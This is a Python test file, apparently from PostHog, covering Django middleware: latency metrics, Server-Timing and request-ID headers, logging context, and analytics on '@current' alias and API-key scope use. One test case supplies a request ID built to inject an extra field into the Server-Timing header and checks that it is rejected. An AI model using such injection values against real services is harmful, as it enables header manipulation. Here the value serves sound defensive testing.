        ("source_web", "Mozilla/5.0", None, "web", ""),
        ("access_method_personal_api_key", "Mozilla/5.0", "personal_api_key", "web", "personal_api_key"),
        ("access_method_oauth", "Mozilla/5.0", "oauth", "web", "oauth"),
    ]
)
def test_chqueries_middleware_api_latency_labels(name, user_agent, access_method, expected_source, expected_access):
    from django.http import HttpResponse
    from django.test import RequestFactory

    from prometheus_client import REGISTRY

    from posthog.clickhouse.query_tagging import tag_queries
    from posthog.middleware import CHQueries

    labels = {
        "view": "project_query-list",
        "route": "api/projects/{team_id}/query/",
        "method": "GET",
        "source": expected_source,
        "access_method": expected_access,
        "status_class": "2xx",
    }

    def sample_count() -> float:
        return REGISTRY.get_sample_value("posthog_api_requests_latency_seconds_count", labels=labels) or 0.0

    before = sample_count()

    def get_response(req):
        if access_method is not None:
            tag_queries(access_method=access_method)
        return HttpResponse("ok")

    request = RequestFactory().get("/api/projects/@current/query/", HTTP_USER_AGENT=user_agent)
    request.resolver_match = resolve(request.path)
    request.user = MagicMock(pk=1, is_authenticated=False)
    request.session = MagicMock(session_key="abc123")

    CHQueries(get_response)(request)

    assert sample_count() - before == 1.0, f"{name}: histogram not observed for labels {labels}"


@parameterized.expand(
    [
        ("ok_2xx", 200, "2xx"),
        ("redirect_3xx", 301, "3xx"),
        ("client_error_4xx", 404, "4xx"),
        ("server_error_5xx", 503, "5xx"),
    ]
)
def test_chqueries_middleware_api_latency_status_class(name, status_code, expected_class):
    from django.http import HttpResponse
    from django.test import RequestFactory

    from prometheus_client import REGISTRY

    from posthog.middleware import CHQueries

    labels = {
        "view": "project_query-list",
        "route": "api/projects/{team_id}/query/",
        "method": "GET",
        "source": "web",
        "access_method": "",
        "status_class": expected_class,
    }

    def sample_count() -> float:
        return REGISTRY.get_sample_value("posthog_api_requests_latency_seconds_count", labels=labels) or 0.0

    before = sample_count()

    request = RequestFactory().get("/api/projects/@current/query/")
    request.resolver_match = resolve(request.path)
    request.user = MagicMock(pk=1, is_authenticated=False)
    request.session = MagicMock(session_key="abc123")

    CHQueries(lambda r: HttpResponse("body", status=status_code))(request)

    assert sample_count() - before == 1.0, f"{name}: expected 1 observation at status_class={expected_class}"


def test_chqueries_middleware_api_latency_records_on_raise():
    from django.test import RequestFactory

    from prometheus_client import REGISTRY

    from posthog.middleware import CHQueries

    labels = {
        "view": "project_query-list",
        "route": "api/projects/{team_id}/query/",
        "method": "GET",
        "source": "web",
        "access_method": "",
        "status_class": "error",
    }

    def sample_count() -> float:
        return REGISTRY.get_sample_value("posthog_api_requests_latency_seconds_count", labels=labels) or 0.0

    before = sample_count()

    def boom(req):
        raise RuntimeError("view exploded")

    request = RequestFactory().get("/api/projects/@current/query/")
    request.resolver_match = resolve(request.path)
    request.user = MagicMock(pk=1, is_authenticated=False)
    request.session = MagicMock(session_key="abc123")

    with pytest.raises(RuntimeError, match="view exploded"):
        CHQueries(boom)(request)

    assert sample_count() - before == 1.0, "exception path must still record latency at status_class=error"


@parameterized.expand(
    [
        ("success", "01234567-89ab-4def-8123-456789abcdef", 200, "01234567-89ab-4def-8123-456789abcdef"),
        ("async", "0123456789AB4DEF8123456789ABCDEF", 202, "01234567-89ab-4def-8123-456789abcdef"),
        ("auth_error", "01234567-89ab-4def-8123-456789abcdef", 401, "01234567-89ab-4def-8123-456789abcdef"),
        ("invalid", 'user@example.com;desc="unsafe"', 400, None),
        ("missing", None, 200, None),
    ]
)
def test_chqueries_middleware_correlates_query_response(
    name: str, request_id: str | None, status_code: int, expected_id: str | None
) -> None:
    from django.contrib.auth.models import AnonymousUser
    from django.contrib.sessions.backends.signed_cookies import SessionStore
    from django.http.response import HttpResponseBase

    from rest_framework.request import Request
    from rest_framework.response import Response

    from posthog.api.query import QueryViewSet, get_query_request_analytics_properties
    from posthog.event_usage import get_request_analytics_properties
    from posthog.middleware import CHQueries

    analytics_props: dict[str, object] = {}
    view = QueryViewSet()
    view.headers = {}

    def get_response(request: HttpRequest) -> HttpResponseBase:
        assert "http_request_id" not in get_request_analytics_properties(request)
        analytics_props.update(get_query_request_analytics_properties(request))
        response = Response(
            {"results": []},
            status=status_code,
            headers={"Server-Timing": "existing;dur=5"},
        )
        return view.finalize_response(Request(request), response)

    request = RequestFactory().get("/api/projects/@current/query/")
    request.user = AnonymousUser()
    request.session = SessionStore()
    with structlog.contextvars.bound_contextvars(request_id=request_id):
        response = CHQueries(get_response)(request)

    assert isinstance(response, Response)
    assert response.status_code == status_code
    assert response.data == {"results": []}
    assert analytics_props.get("http_request_id") == expected_id
    if expected_id:
        assert response["X-Request-ID"] == expected_id
        assert response["Server-Timing"] == f'existing;dur=5, request_id;desc="{expected_id}"'
    else:
        assert "X-Request-ID" not in response
        assert response["Server-Timing"] == "existing;dur=5"


@override_settings(CAPTURE_TIME_TO_SEE_DATA=True)
def test_query_time_counting_middleware_preserves_request_identity() -> None:
    from posthog.middleware import QueryTimeCountingMiddleware

    request_id_timing = 'request_id;desc="01234567-89ab-4def-8123-456789abcdef"'
    middleware = QueryTimeCountingMiddleware(
        get_response=lambda request: HttpResponse(headers={"Server-Timing": request_id_timing})
    )
    response = middleware(RequestFactory().get("/api/projects/@current/insights/"))

    assert response["Server-Timing"].startswith(f"{request_id_timing}, django;dur=")


def test_query_time_counting_middleware_emits_durations_in_milliseconds() -> None:
    from posthog.middleware import QueryTimeCountingMiddleware

    middleware = QueryTimeCountingMiddleware(get_response=lambda r: None)
    header = middleware._construct_header(
        durations_ms={"django": 2050.4, "pg": 1490.6, "pg_max": 1200.0, "ch": 0.0, "ch_max": 0.0},
        counts={"pg_count": 17, "pg_slow": 2, "ch_count": 0, "ch_slow": 0},
    )

    assert "django;dur=2050" in header
    assert "pg;dur=1491" in header
    assert "pg_max;dur=1200" in header
    assert 'pg_count;desc="17"' in header
    assert 'pg_slow;desc="2"' in header


@parameterized.expand(
    [
        ("/api/projects/@current/insights/", True),
        ("/api/projects/@current/dashboards/", True),
        ("/api/projects/@current/property_definitions/", True),
        ("/", True),
        ("/insights/abc123", True),
        ("/dashboard/42", True),
        ("/project/2/insights", True),
        ("/api/projects/@current/feature_flags/", False),
    ]
)
def test_query_time_counting_middleware_should_instrument(path, expected) -> None:
    from django.test import RequestFactory

    from posthog.middleware import QueryTimeCountingMiddleware

    middleware = QueryTimeCountingMiddleware(get_response=lambda r: None)
    request = RequestFactory().get(path)

    assert middleware._should_instrument(request) is expected


def _insight_detail(request: HttpRequest, project_id: int, pk: int) -> HttpResponse:
    assert len(connection.execute_wrappers) == 1
    return HttpResponse()


def _dashboard_detail(request: HttpRequest, project_id: int, pk: int) -> HttpResponse:
    request._pg_queries_labels = {"dashboard_v2": "true", "omit_results": "true", "sql_tiles": "21-50"}  # type: ignore[attr-defined]
    return HttpResponse()


class _PgQueryCountRoutes:
    urlpatterns = [
        path("api/projects/<int:project_id>/insights/<int:pk>/", _insight_detail, name="insight-detail"),
        path("api/projects/<int:project_id>/dashboards/<int:pk>/", _dashboard_detail, name="project_dashboards-detail"),
    ]


@override_settings(ROOT_URLCONF=_PgQueryCountRoutes, MIDDLEWARE=["posthog.middleware.QueryTimeCountingMiddleware"])
class TestQueryTimeCountingMiddlewarePgQueryMetric(SimpleTestCase):
    @parameterized.expand(
        [
            ("server_timing_on", True, "GET", "GET"),
            ("server_timing_off", False, "POST", "POST"),
            ("unknown_method", False, "PURGE", "other"),
        ]
    )
    def test_records_route_name_not_path(
        self, _name: str, capture_time_to_see_data: bool, method: str, expected_method_label: str
    ) -> None:
        client = MagicMock()
        with (
            override_settings(CAPTURE_TIME_TO_SEE_DATA=capture_time_to_see_data),
            patch("posthog.middleware.posthoganalytics.default_client", client),
        ):
            self.client.generic(method, "/api/projects/2/insights/7/")

        client.metrics.histogram.assert_called_once_with(
            "api.request.pg_queries",
            0,
            unit="{query}",
            attributes={"route": "insight-detail", "method": expected_method_label, "status_class": "2xx"},
        )

    def test_adds_labels_a_view_stashed_on_the_request(self) -> None:
        client = MagicMock()
        with patch("posthog.middleware.posthoganalytics.default_client", client):
            self.client.get("/api/projects/2/dashboards/7/")

        client.metrics.histogram.assert_called_once_with(
            "api.request.pg_queries",
            0,
            unit="{query}",
            attributes={
                "route": "project_dashboards-detail",
                "method": "GET",
                "status_class": "2xx",
                "dashboard_v2": "true",
                "omit_results": "true",
                "sql_tiles": "21-50",
            },
        )

    @parameterized.expand([("unresolved_api_path", "/api/unknown/"), ("non_api_path", "/insights/7/")])
    def test_skips_requests_without_an_api_route(self, _name: str, path_: str) -> None:
        client = MagicMock()
        with patch("posthog.middleware.posthoganalytics.default_client", client):
            self.client.get(path_)

        client.metrics.histogram.assert_not_called()


class TestPerRequestLoggingContextMiddlewareMcpHeaders(SimpleTestCase):
    """Covers MCP session header binding inside `per_request_logging_context_middleware`."""

    def _run_middleware(self, **headers):
        captured: dict[str, Any] = {}

        def get_response(request):
            captured["ctx"] = dict(structlog.contextvars.get_contextvars())
            return HttpResponse()

        try:
            structlog.contextvars.clear_contextvars()
            middleware = per_request_logging_context_middleware(get_response)
            request = RequestFactory().get("/", **headers)
            middleware(request)
        finally:
            structlog.contextvars.clear_contextvars()
        return captured["ctx"]

    @parameterized.expand(
        [
            (
                "both_headers_present",
                {
                    "HTTP_X_POSTHOG_MCP_SESSION_ID": "abc123session",
                    "HTTP_X_POSTHOG_MCP_CONVERSATION_ID": "01984ad9-bda4-7000-8000-abcdef012345",
                },
                "abc123session",
                "01984ad9-bda4-7000-8000-abcdef012345",
            ),
            (
                "session_id_alone",
                {"HTTP_X_POSTHOG_MCP_SESSION_ID": "abc123session"},
                "abc123session",
                None,
            ),
            (
                "conversation_id_alone",
                {"HTTP_X_POSTHOG_MCP_CONVERSATION_ID": "01984ad9-bda4-7000-8000-abcdef012345"},
                None,
                "01984ad9-bda4-7000-8000-abcdef012345",
            ),
        ]
    )
    def test_binds_mcp_ids_when_present(self, _name, headers, expected_session, expected_conversation):
        with patch("posthog.middleware.trace") as mock_trace:
            span = MagicMock()
            mock_trace.get_current_span.return_value = span
            ctx = self._run_middleware(**headers)

        if expected_session is not None:
            assert ctx["mcp_session_id"] == expected_session
            span.set_attribute.assert_any_call("mcp.session_id", expected_session)
        else:
            assert "mcp_session_id" not in ctx
        if expected_conversation is not None:
            assert ctx["mcp_conversation_id"] == expected_conversation
            span.set_attribute.assert_any_call("mcp.conversation_id", expected_conversation)
        else:
            assert "mcp_conversation_id" not in ctx

    def test_no_mcp_keys_bound_when_headers_absent(self):
        with patch("posthog.middleware.trace") as mock_trace:
            span = MagicMock()
            mock_trace.get_current_span.return_value = span
            ctx = self._run_middleware()

        assert "mcp_session_id" not in ctx
        assert "mcp_conversation_id" not in ctx
        assert "sessionId" not in ctx
        span.set_attribute.assert_not_called()

    @parameterized.expand(
        [
            ("plain", "01a11c97-2437-72c0-b147-66a8e9f56ec3", "01a11c97-2437-72c0-b147-66a8e9f56ec3"),
            ("control_chars_stripped", "01a11c97-2437\n-72c0", "01a11c97-2437-72c0"),
            ("blank", "   ", None),
        ]
    )
    def test_binds_frontend_session_id(self, _name: str, header_value: str, expected: str | None) -> None:
        with patch("posthog.middleware.trace") as mock_trace:
            span = MagicMock()
            mock_trace.get_current_span.return_value = span
            ctx = self._run_middleware(HTTP_X_POSTHOG_SESSION_ID=header_value)

        if expected is None:
            assert "sessionId" not in ctx
            span.set_attribute.assert_not_called()
        else:
            assert ctx["sessionId"] == expected
            span.set_attribute.assert_any_call("sessionId", expected)


class TestUserLoggingContextMiddleware(APIBaseTest):
    def _run_middleware(self, user: User | AnonymousUser) -> tuple[dict[str, Any], MagicMock]:
        captured: dict[str, Any] = {}

        def get_response(request: HttpRequest) -> HttpResponse:
            captured["ctx"] = dict(structlog.contextvars.get_contextvars())
            return HttpResponse()

        request = RequestFactory().get("/")
        request.user = user
        try:
            structlog.contextvars.clear_contextvars()
            with patch("posthog.middleware.trace") as mock_trace:
                span = MagicMock()
                mock_trace.get_current_span.return_value = span
                user_logging_context_middleware(get_response)(request)
        finally:
            structlog.contextvars.clear_contextvars()
        return captured["ctx"], span

    def test_binds_team_and_distinct_id_for_authenticated_user(self) -> None:
        ctx, span = self._run_middleware(self.user)

        assert ctx["team_id"] == self.team.pk
        assert ctx["posthogDistinctId"] == self.user.distinct_id
        span.set_attribute.assert_called_once_with("posthogDistinctId", self.user.distinct_id)

    def test_binds_nothing_for_anonymous_user(self) -> None:
        ctx, span = self._run_middleware(AnonymousUser())

        assert "team_id" not in ctx
        assert "posthogDistinctId" not in ctx
        span.set_attribute.assert_not_called()


@parameterized.expand(
    [
        ("project", "/api/projects/@current/query/", CurrentAliasScope.PROJECT),
        ("environment", "/api/environments/@current/web_vitals", CurrentAliasScope.PROJECT),
        ("organization", "/api/organizations/@current/members/", CurrentAliasScope.ORGANIZATION),
        ("organization_detail", "/api/organizations/@current", CurrentAliasScope.ORGANIZATION),
        ("personal_api_key", "/api/personal_api_keys/@current/", CurrentAliasScope.PERSONAL_API_KEY),
        ("numeric_project", "/api/projects/123/query/", None),
        ("alias_deeper_in_path", "/api/projects/123/feature_flags/@current/", None),
        ("unknown_collection", "/api/users/@current/", None),
        ("non_api", "/project/@current/insights", None),
    ]
)
def test_current_alias_scope(_name: str, path: str, expected: CurrentAliasScope | None) -> None:
    assert current_alias_scope(path) == expected


class TestCurrentAliasUsage(APIBaseTest):
    def setUp(self) -> None:
        super().setUp()
        cache.clear()

    def _alias_events(self, capture: MagicMock, event: str = CURRENT_ALIAS_USED_EVENT) -> list[Mapping[str, Any]]:
        return [call.kwargs for call in capture.call_args_list if call.kwargs.get("event") == event]

    def test_reports_each_credential_caller_once_per_route(self) -> None:
        token = generate_random_token_personal()
        PersonalAPIKey.objects.create(
            user=self.user, label="Reporting script", secure_value=hash_key_value(token), scopes=["*"]
        )

        with patch("posthog.event_usage.posthoganalytics.capture") as capture:
            self.client.get("/api/projects/@current/")
            self.client.logout()
            self.client.get("/api/projects/@current/", HTTP_AUTHORIZATION=f"Bearer {token}")
            self.client.get("/api/projects/@current/", HTTP_AUTHORIZATION=f"Bearer {token}")

        events = self._alias_events(capture)
        assert len(events) == 1
        assert events[0]["distinct_id"] == self.user.distinct_id
        assert events[0]["groups"]["organization"] == str(self.organization.id)
        assert {key: events[0]["properties"][key] for key in ("access_method", "route", "scope", "api_key_label")} == {
            "access_method": "personal_api_key",
            "route": "api/projects/{id}/",
            "scope": CurrentAliasScope.PROJECT,
            "api_key_label": "Reporting script",
        }

    def test_reports_each_oauth_application_separately(self) -> None:
        tokens = {}
        for name in ("Reporting app", "Sync app"):
            application = OAuthApplication.objects.create(
                name=name,
                client_type=OAuthApplication.CLIENT_CONFIDENTIAL,
                authorization_grant_type=OAuthApplication.GRANT_AUTHORIZATION_CODE,
                redirect_uris="https://example.com/callback",
                algorithm="RS256",
                organization=self.organization,
                user=self.user,
            )
            token = OAuthAccessToken.objects.create(
                user=self.user,
                application=application,
                token=f"pha_{name.split()[0].lower()}_token",
                expires=timezone.now() + timedelta(hours=1),
                scope="project:read",
            )
            tokens[token.token] = str(application.id)

        with patch("posthog.event_usage.posthoganalytics.capture") as capture:
            self.client.get("/api/projects/@current/")
            self.client.logout()
            for token in [*tokens, *tokens]:
                self.client.get("/api/projects/@current/", HTTP_AUTHORIZATION=f"Bearer {token}")

        events = self._alias_events(capture)
        assert [
            (event["properties"]["access_method"], event["properties"]["oauth_application_id"]) for event in events
        ] == [("oauth", application_id) for application_id in tokens.values()]

    @parameterized.expand(
        [
            ("unscoped_key_on_project", "/api/projects/@current/", None, status.HTTP_200_OK, ("user", False)),
            (
                "project_scoped_key_on_project",
                "/api/projects/@current/",
                "own_team",
                status.HTTP_200_OK,
                ("user", True),
            ),
            (
                "key_listing_a_project_outside_its_organization",
                "/api/projects/@current/",
                "own_and_foreign_team_in_own_organization",
                status.HTTP_200_OK,
                ("user", True),
            ),
            (
                "key_scoped_to_another_project",
                "/api/projects/@current/",
                "other_team",
                status.HTTP_403_FORBIDDEN,
                ("user", True),
            ),
            (
                "project_token_on_a_nested_project_route",
                "/api/projects/@current/feature_flags/?token={project_token}",
                None,
                status.HTTP_200_OK,
                ("token", False),
            ),
            (
                "unscoped_key_on_organization",
                "/api/organizations/@current/members/",
                None,
                status.HTTP_200_OK,
                ("user", False),
            ),
            (
                "project_scoped_key_on_organization",
                "/api/organizations/@current/members/",
                "own_team",
                status.HTTP_403_FORBIDDEN,
                ("user", True),
            ),
            (
                "organization_scoped_key_on_organization",
                "/api/organizations/@current/members/",
                "own_organization",
                status.HTTP_200_OK,
                ("user", True),
            ),
            (
                "project_scoped_key_on_a_view_outside_the_mixin",
                "/api/user_home_settings/@me/",
                "own_team",
                status.HTTP_200_OK,
                ("user", True),
            ),
            (
                "unscoped_key_on_a_view_outside_the_mixin",
                "/api/user_home_settings/@me/",
                None,
                status.HTTP_200_OK,
                ("user", False),
            ),
        ]
    )
    def test_reports_what_decided_the_scope(
        self, _name: str, path: str, key_scope: str | None, expected_status: int, expected: tuple[str, bool]
    ) -> None:
        other_team = Team.objects.create(organization=self.organization, name="Other project")
        foreign_team = create_team(organization=create_organization(name="Foreign"))
        scoping_by_kind: dict[str | None, dict[str, list[int] | list[str]]] = {
            None: {},
            "own_team": {"scoped_teams": [self.team.id]},
            "other_team": {"scoped_teams": [other_team.id]},
            "own_and_foreign_team_in_own_organization": {
                "scoped_teams": [self.team.id, foreign_team.id],
                "scoped_organizations": [str(self.organization.id)],
            },
            "own_organization": {"scoped_organizations": [str(self.organization.id)]},
        }
        token = generate_random_token_personal()
        PersonalAPIKey.objects.create(
            user=self.user, secure_value=hash_key_value(token), scopes=["*"], **scoping_by_kind[key_scope]
        )
        self.client.logout()

        with patch("posthog.event_usage.posthoganalytics.capture") as capture:
            response = self.client.get(
                path.format(project_token=self.team.api_token), HTTP_AUTHORIZATION=f"Bearer {token}"
            )

        assert response.status_code == expected_status
        [event] = self._alias_events(capture) + self._alias_events(capture, FLAT_ROUTE_USED_EVENT)
        assert (event["properties"]["project_from"], event["properties"]["credential_pins_scope"]) == expected

    @parameterized.expand(
        [
            ("flat_route_follows_the_user", "/api/feature_flag/", False, [("api/feature_flag/", "user")]),
            ("flat_route_with_a_token", "/api/cohort/", True, [("api/cohort/", "token")]),
            ("nested_route", "/api/projects/{team_id}/feature_flags/", False, []),
            (
                "view_outside_the_mixin",
                "/api/user_home_settings/@me/",
                False,
                [("api/user_home_settings/{uuid}/", "user")],
            ),
        ]
    )
    def test_reports_flat_route_callers(
        self, _name: str, path: str, with_token: bool, expected: list[tuple[str, str]]
    ) -> None:
        token = generate_random_token_personal()
        PersonalAPIKey.objects.create(user=self.user, secure_value=hash_key_value(token), scopes=["*"])
        self.client.logout()
        query = {"token": self.team.api_token} if with_token else {}

        with patch("posthog.event_usage.posthoganalytics.capture") as capture:
            response = self.client.get(path.format(team_id=self.team.id), query, HTTP_AUTHORIZATION=f"Bearer {token}")

        assert response.status_code == status.HTTP_200_OK
        events = self._alias_events(capture, FLAT_ROUTE_USED_EVENT)
        assert [(event["properties"]["route"], event["properties"]["project_from"]) for event in events] == expected

    @parameterized.expand(
        [
            ("token_for_the_path_project", "{id}/feature_flags", "path_team", "key", [(True, "path_team")]),
            ("token_for_another_project", "{id}/feature_flags", "other_project", "key", [(False, "other_project")]),
            (
                "sibling_environment_on_a_project_route",
                "{id}/feature_flags",
                "sibling_environment",
                "key",
                [(True, "sibling_environment")],
            ),
            (
                "sibling_environment_on_a_team_route",
                "{id}/insights",
                "sibling_environment",
                "key",
                [(False, "sibling_environment")],
            ),
            ("signed_path_id", "+{id}/feature_flags", "other_project", "key", [(False, "other_project")]),
            ("session_caller", "{id}/feature_flags", "other_project", "session", [(False, "other_project")]),
            ("no_token", "{id}/feature_flags", None, "key", []),
        ]
    )
    def test_reports_tokens_on_routes_that_name_a_project(
        self, _name: str, path: str, token_team: str | None, caller: str, expected: list[tuple[bool, str]]
    ) -> None:
        teams = {
            "path_team": self.team,
            "other_project": Team.objects.create(organization=self.organization, name="Other project"),
            "sibling_environment": Team.objects.create(organization=self.organization, project=self.team.project),
        }
        headers: dict[str, str] = {}
        if caller == "key":
            key = generate_random_token_personal()
            PersonalAPIKey.objects.create(user=self.user, secure_value=hash_key_value(key), scopes=["*"])
            self.client.logout()
            headers["Authorization"] = f"Bearer {key}"
        query = {"token": teams[token_team].api_token} if token_team else {}

        with patch("posthog.event_usage.posthoganalytics.capture") as capture:
            response = self.client.get(f"/api/projects/{path.format(id=self.team.id)}/", query, headers=headers)

        assert response.status_code == status.HTTP_200_OK
        events = self._alias_events(capture, TOKEN_ON_PROJECT_PATH_USED_EVENT)
        assert [(event["properties"]["token_matches_path"], event["properties"]["team_id"]) for event in events] == [
            (matches, teams[team].id) for matches, team in expected
        ]

    @parameterized.expand(
        [
            ("path_id", "session", "/api/projects/{project_id}/feature_flags/", None, ("project", "path", "same")),
            (
                "alias_follows_the_user",
                "session",
                "/api/projects/@current/feature_flags/",
                None,
                ("project", "", "unplaced"),
            ),
            (
                "path_and_token_disagree",
                "key",
                "/api/projects/{project_id}/feature_flags/",
                "other",
                ("project", "path", "different"),
            ),
            (
                "token_on_a_view_that_refuses_it",
                "key",
                "/api/projects/@current/feature_flags/",
                "own",
                ("project", "", "unplaced"),
            ),
            (
                "token_on_prompt_views",
                "key",
                "/api/environments/@current/llm_prompts/",
                "own",
                ("team", "token", "same"),
            ),
            (
                "organization_alias",
                "session",
                "/api/organizations/@current/members/",
                None,
                ("organization", "", "unplaced"),
            ),
            ("flat_route", "session", "/api/feature_flag/", None, ("project", "", "unplaced")),
        ]
    )
    def test_records_where_the_request_names_its_scope(
        self, _name: str, caller: str, url: str, token: str | None, expected: tuple[str, str, str]
    ) -> None:
        other_team = Team.objects.create(organization=self.organization, name="Other project")
        headers: dict[str, str] = {}
        if caller == "key":
            key = generate_random_token_personal()
            PersonalAPIKey.objects.create(user=self.user, secure_value=hash_key_value(key), scopes=["*"])
            self.client.logout()
            headers["Authorization"] = f"Bearer {key}"
        query = {"token": {"own": self.team, "other": other_team}[token].api_token} if token else {}
        client = MagicMock()

        with patch("posthog.api.current_alias_usage.posthoganalytics.default_client", client):
            self.client.get(url.format(project_id=self.team.project_id), query, headers=headers)

        shadows = [
            call.kwargs["attributes"]
            for call in client.metrics.count.call_args_list
            if call.args[0] == REQUEST_SCOPE_SHADOW_METRIC
        ]
        assert [(shadow["level"], shadow["source"], shadow["outcome"]) for shadow in shadows] == [expected]

    def test_a_refused_request_leaves_the_selected_project_unset(self) -> None:
        self.user.current_team = None
        self.user.save(update_fields=["current_team"])

        response = self.client.get("/api/feature_flag/")

        assert response.status_code == status.HTTP_403_FORBIDDEN
        self.user.refresh_from_db()
        assert self.user.current_team_id is None

    def test_recording_failure_does_not_fail_the_request(self) -> None:
        token = generate_random_token_personal()
        PersonalAPIKey.objects.create(user=self.user, secure_value=hash_key_value(token), scopes=["*"])
        self.client.logout()

        with patch("posthog.api.current_alias_usage.dedupe_cache.add", side_effect=ConnectionError("redis is down")):
            response = self.client.get("/api/projects/@current/", HTTP_AUTHORIZATION=f"Bearer {token}")

        assert response.status_code == status.HTTP_200_OK
